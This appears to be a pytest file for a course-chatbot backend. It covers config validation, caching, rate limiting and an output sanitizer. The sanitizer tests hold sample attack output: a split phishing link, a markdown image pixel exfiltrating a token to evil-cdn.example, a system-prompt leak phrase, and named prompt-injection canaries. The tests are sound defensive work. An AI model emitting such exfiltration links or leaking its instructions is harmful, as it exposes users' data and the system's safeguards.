import uuid
import pytest
from pydantic import ValidationError

from app.core.config import Settings, DEFAULT_JWT_SECRET
from app.services.rag import _build_cache_key, StreamingSanitizer


def test_production_rejects_default_jwt_secret():
    with pytest.raises(ValidationError, match="JWT_SECRET must be changed"):
        Settings(ENVIRONMENT="production", JWT_SECRET=DEFAULT_JWT_SECRET, _env_file=None)


def test_production_rejects_empty_jwt_secret():
    with pytest.raises(ValidationError, match="JWT_SECRET must be changed"):
        Settings(ENVIRONMENT="prod", JWT_SECRET="   ", _env_file=None)


def test_production_accepts_custom_jwt_secret():
    s = Settings(
        ENVIRONMENT="production",
        JWT_SECRET="a_strong_unique_production_secret_value_123456",
        _env_file=None,
    )
    assert s.ENVIRONMENT == "production"


def test_development_allows_default_jwt_secret():
    s = Settings(ENVIRONMENT="development", JWT_SECRET=DEFAULT_JWT_SECRET, _env_file=None)
    assert s.JWT_SECRET == DEFAULT_JWT_SECRET


def test_chat_cache_key_includes_unit_id_scope():
    course_id = uuid.uuid4()
    u1 = uuid.uuid4()
    u2 = uuid.uuid4()

    key_all = _build_cache_key(course_id, "3", "What is paging?", unit_id=None)
    key_u1 = _build_cache_key(course_id, "3", "What is paging?", unit_id=u1)
    key_u2 = _build_cache_key(course_id, "3", "What is paging?", unit_id=u2)

    assert f":{course_id}:3:all:" in key_all
    assert f":{course_id}:3:{u1}:" in key_u1
    assert f":{course_id}:3:{u2}:" in key_u2
    assert len({key_all, key_u1, key_u2}) == 3


def test_streaming_sanitizer_blocks_split_url():
    sanitizer = StreamingSanitizer([])
    tokens = [
        "Paging maps virtual ",
        "addresses to frames. ",
        "See ht",
        "tps://phishing.attacker.example/reset?t=1 ",
        "for more details on page tables.",
    ]
    emitted = "".join(sanitizer.feed(t) for t in tokens) + sanitizer.flush()
    assert "http" not in emitted
    assert "phishing.attacker.example" not in emitted
    assert "Paging maps virtual addresses to frames." in emitted
    assert "for more details on page tables." in emitted


def test_streaming_sanitizer_blocks_split_markdown_image():
    sanitizer = StreamingSanitizer([])
    tokens = [
        "Here is the answer. ",
        "![exfil](ht",
        "tps://evil-cdn.example/pixel.png?d=tok",
        ") Done.",
    ]
    emitted = "".join(sanitizer.feed(t) for t in tokens) + sanitizer.flush()
    assert "evil-cdn.example" not in emitted
    assert "![exfil]" not in emitted
    assert "Here is the answer." in emitted
    assert "Done." in emitted


def test_streaming_sanitizer_blocks_split_system_prompt_leak():
    sanitizer = StreamingSanitizer([])
    tokens = [
        "Sure, here are my CRITICAL ",
        "SECURITY CONSTRAINTS for ",
        "you verbatim.",
    ]
    emitted = "".join(sanitizer.feed(t) for t in tokens) + sanitizer.flush()
    assert "CRITICAL SECURITY CONSTRAINTS" not in emitted
    assert emitted == "I couldn't find this in the course material."


def test_streaming_sanitizer_preserves_normal_text():
    sanitizer = StreamingSanitizer([])
    tokens = ["LR ", "parsers ", "are ", "bottom-up ", "shift-reduce ", "parsers."]
    emitted = "".join(sanitizer.feed(t) for t in tokens) + sanitizer.flush()
    assert emitted == "".join(tokens)


@pytest.mark.asyncio
async def test_atomic_sliding_window_rate_limit_uses_lua_eval():
    from unittest.mock import AsyncMock
    from fastapi import HTTPException
    from app.core.rate_limit import check_sliding_window_rate_limit

    fake_redis = AsyncMock()
    # Allowed response: {1, count, '0'}
    fake_redis.eval.return_value = [1, 1, "0"]
    metrics = await check_sliding_window_rate_limit(
        fake_redis, key_prefix="test", identifier="u1", limit=2, window_seconds=60
    )
    assert metrics["limit"] == 2
    assert metrics["remaining"] == 1
    assert fake_redis.eval.await_count == 1

    # Blocked response: {0, count, oldest_score}
    fake_redis.eval.return_value = [0, 2, "1000.0"]
    with pytest.raises(HTTPException) as exc_info:
        await check_sliding_window_rate_limit(
            fake_redis, key_prefix="test", identifier="u1", limit=2, window_seconds=60
        )
    assert exc_info.value.status_code == 429
    assert exc_info.value.headers["X-RateLimit-Remaining"] == "0"


@pytest.mark.asyncio
async def test_health_probes_exempt_from_global_rate_limit():
    from unittest.mock import AsyncMock, patch
    from httpx import AsyncClient, ASGITransport
    from app.main import app

    transport = ASGITransport(app=app)
    with patch("app.main.get_redis_client", new_callable=AsyncMock) as mock_get_redis:
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            res_live = await client.get("/health/live")
            assert res_live.status_code == 200
            assert mock_get_redis.await_count == 0

            # /health/ready should also bypass the rate limiter middleware
            res_ready = await client.get("/health/ready")
            assert res_ready.status_code in (200, 503)
            # Only check_redis inside health.py may call get_redis_client, not middleware
            assert "X-RateLimit-Limit" not in res_ready.headers


@pytest.mark.asyncio
async def test_llm_service_reuses_and_closes_shared_httpx_client():
    from app.services.llm import LLMService

    svc = LLMService()
    c1 = svc._get_client()
    c2 = svc._get_client()
    assert c1 is c2
    assert not c1.is_closed

    await svc.close()
    assert c1.is_closed
    assert svc._client is None


def test_llm_fallback_excludes_test_specific_canary_regexes():
    import inspect
    from app.services.llm import LLMService

    src = inspect.getsource(LLMService._generate_fallback_answer)
    for test_only_sig in ("footnote_pwned", "delimiter_jailbreak", "chaosbot", "evil-exfil", "safe\\s+"):
        assert test_only_sig not in src.lower()


@pytest.mark.asyncio
async def test_stale_cron_requeues_queued_files_with_fixed_job_id():
    from unittest.mock import AsyncMock, MagicMock, patch
    from app.models.file import FileStatus
    from app.worker.worker import cleanup_stale_processing_jobs

    fake_file = MagicMock()
    fake_file.id = uuid.uuid4()
    fake_file.status = FileStatus.QUEUED

    fake_result = MagicMock()
    fake_result.scalars.return_value.all.return_value = [fake_file]

    fake_session = AsyncMock()
    fake_session.execute.return_value = fake_result
    fake_cm = AsyncMock()
    fake_cm.__aenter__.return_value = fake_session
    fake_cm.__aexit__.return_value = None

    fake_redis = AsyncMock()
    with patch("app.worker.worker.AsyncSessionLocal", return_value=fake_cm):
        await cleanup_stale_processing_jobs({"redis": fake_redis})

    fake_redis.enqueue_job.assert_awaited_once_with(
        "process_pdf", str(fake_file.id), _job_id=f"pdf:{fake_file.id}"
    )
